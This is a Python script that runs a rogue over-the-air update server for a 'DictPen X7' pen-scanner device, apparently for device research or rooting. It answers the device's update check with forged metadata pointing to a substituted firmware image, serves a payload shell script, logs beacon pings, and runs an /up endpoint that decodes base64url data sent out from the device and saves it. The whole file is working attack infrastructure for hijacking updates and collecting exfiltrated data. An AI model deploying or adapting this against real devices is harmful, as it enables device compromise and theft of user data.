"""Round-2 OTA server for the DictPen X7 diagnostic package.

Serves:
  port 80    POST /product/<id>/<token>/ota/checkVersion  -> forged metadata
             GET  /payload.sh                             -> the real payload script
             GET  /up?tag=<tag>&d=<base64url>             -> exfiltration sink
             GET  /ping?tag=<tag>[&neutered=1]            -> beacon
             GET  /health                                 -> ok
  port 14514 GET/HEAD /<image>.img with HTTP Range        -> the firmware image

Run:  python run_ota2.py --ip 192.168.137.1
"""

import argparse
import base64
import binascii
import json
import os
import re
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

DEFAULTS = {
    "image": "fw_4.8.6_diag2.img",
    "metadata": "ota_diag2.json",
    "payload": "payload.sh",
}


def make_servers(ip, directory, image_name, metadata_name, payload_name):
    image_path = os.path.join(directory, image_name)
    metadata_path = os.path.join(directory, metadata_name)
    payload_path = os.path.join(directory, payload_name)

    with open(metadata_path, "r", encoding="utf-8") as stream:
        metadata = json.load(stream)
    url = "http://%s:14514/%s" % (ip, image_name)
    metadata["data"]["version"]["bakUrl"] = url
    metadata["data"]["version"]["deltaUrl"] = url
    response = json.dumps(metadata, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    image_size = os.path.getsize(image_path)

    def log_line(name, text):
        with open(os.path.join(directory, name), "a", encoding="utf-8") as stream:
            stream.write("%s %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), text))

    class ApiHandler(BaseHTTPRequestHandler):
        def log_message(self, fmt, *args):
            print("[API] " + fmt % args, flush=True)

        def send_json(self, payload):
            body = json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json;charset=UTF-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(body)

        def send_text(self, text):
            body = text.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Connection", "close")
            self.end_headers()
            self.wfile.write(body)

        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0"))
            body = self.rfile.read(length)
            path = urlsplit(self.path).path
            log_line("ota_requests.log", "POST %s bytes=%d from %s" % (path, len(body), self.client_address[0]))
            print("[API] POST %s bytes=%d from %s" % (path, len(body), self.client_address[0]), flush=True)
            if path.endswith("/ota/checkVersion"):
                with open(os.path.join(directory, "checkversion.log"), "ab") as stream:
                    stream.write(body + b"\n")
                self.send_json(metadata)
                return
            self.send_json({"status": 1000, "msg": "success", "data": {}})

        def do_GET(self):
            parts = urlsplit(self.path)
            path = parts.path
            if path == "/health":
                self.send_text("ok\n")
                return
            if path == "/payload.sh":
                try:
                    with open(payload_path, "rb") as stream:
                        body = stream.read()
                except OSError as exc:
                    log_line("ota_requests.log", "GET payload.sh FAILED %s" % exc)
                    self.send_error(404)
                    return
                log_line("ota_requests.log", "GET payload.sh %d bytes from %s" % (len(body), self.client_address[0]))
                print("[API] payload.sh served %d bytes" % len(body), flush=True)
                self.send_response(200)
                self.send_header("Content-Type", "text/plain; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.send_header("Connection", "close")
                self.end_headers()
                self.wfile.write(body)
                return
            if path == "/up":
                query = parse_qs(parts.query, keep_blank_values=True)
                tag = (query.get("tag") or ["?"])[0]
                data = (query.get("d") or [""])[0]
                raw = b""
                if data:
                    padded = data.replace("-", "+").replace("_", "/")
                    padded += "=" * (-len(padded) % 4)
                    try:
                        raw = base64.b64decode(padded)
                    except (binascii.Error, ValueError) as exc:
                        raw = ("DECODE_ERROR:%s\n" % exc).encode("utf-8")
                stamp = time.strftime("%H%M%S")
                name = "upload_%s_%s.txt" % (re.sub(r"[^A-Za-z0-9_.-]", "_", tag), stamp)
                with open(os.path.join(directory, name), "wb") as stream:
                    stream.write(raw)
                log_line("uploads.log", "tag=%s bytes=%d file=%s" % (tag, len(raw), name))
                print("[API] UPLOAD tag=%s bytes=%d -> %s" % (tag, len(raw), name), flush=True)
                self.send_text("ok\n")
                return
            if path == "/ping":
                query = parse_qs(parts.query, keep_blank_values=True)
                log_line("pings.log", "PING " + parts.query)
                print("[API] PING %s" % parts.query, flush=True)
                self.send_text("ok\n")
                return
            log_line("ota_requests.log", "GET %s (unknown)" % path)
            self.send_json({"status": 1000, "msg": "success", "data": {}})

    class ImageHandler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, fmt, *args):
            print("[IMG] " + fmt % args, flush=True)

        def parse_range(self):
            value = self.headers.get("Range")
            if not value:
                return None
            match = re.fullmatch(r"bytes=(\d*)-(\d*)", value.strip())
            if not match:
                raise ValueError("Unsupported Range")
            first, last = match.groups()
            if not first and not last:
                raise ValueError("Empty Range")
            if not first:
                length = int(last)
                start = max(0, image_size - length)
                end = image_size - 1
            else:
                start = int(first)
                end = int(last) if last else image_size - 1
                end = min(end, image_size - 1)
            if start < 0 or start >= image_size or end < start:
                raise ValueError("Range outside file")
            return start, end

        def serve(self, send_body):
            if urlsplit(self.path).path != "/" + image_name:
                self.send_error(404)
                return
            try:
                byte_range = self.parse_range()
            except ValueError:
                self.send_response(416)
                self.send_header("Content-Range", "bytes */%d" % image_size)
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            start, end = byte_range or (0, image_size - 1)
            length = end - start + 1
            self.send_response(206 if byte_range else 200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Accept-Ranges", "bytes")
            self.send_header("Content-Length", str(length))
            if byte_range:
                self.send_header("Content-Range", "bytes %d-%d/%d" % (start, end, image_size))
            self.end_headers()
            if not send_body:
                return
            print("[IMG] %s bytes=%d-%d" % (self.command, start, end), flush=True)
            with open(image_path, "rb") as stream:
                stream.seek(start)
                remaining = length
                while remaining:
                    data = stream.read(min(1024 * 1024, remaining))
                    if not data:
                        break
                    self.wfile.write(data)
                    remaining -= len(data)

        def do_GET(self):
            self.serve(True)

        def do_HEAD(self):
            self.serve(False)

    api = ThreadingHTTPServer((ip, 80), ApiHandler)
    image = ThreadingHTTPServer((ip, 14514), ImageHandler)
    return api, image


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Serve the round-2 DictPen X7 diagnostic OTA")
    parser.add_argument("--ip", default="192.168.137.1")
    parser.add_argument("--dir", default=os.path.dirname(os.path.abspath(__file__)))
    parser.add_argument("--image", default=DEFAULTS["image"])
    parser.add_argument("--metadata", default=DEFAULTS["metadata"])
    parser.add_argument("--payload", default=DEFAULTS["payload"])
    args = parser.parse_args()
    api_server, image_server = make_servers(
        args.ip, args.dir, args.image, args.metadata, args.payload
    )
    thread = threading.Thread(target=image_server.serve_forever, daemon=True)
    thread.start()
    print("API   : http://%s:80/product/1715159243/b818ddbbf6baa464/ota/checkVersion" % args.ip, flush=True)
    print("Payload: http://%s:80/payload.sh" % args.ip, flush=True)
    print("Image : http://%s:14514/%s" % (args.ip, args.image), flush=True)
    try:
        api_server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        api_server.shutdown()
        image_server.shutdown()
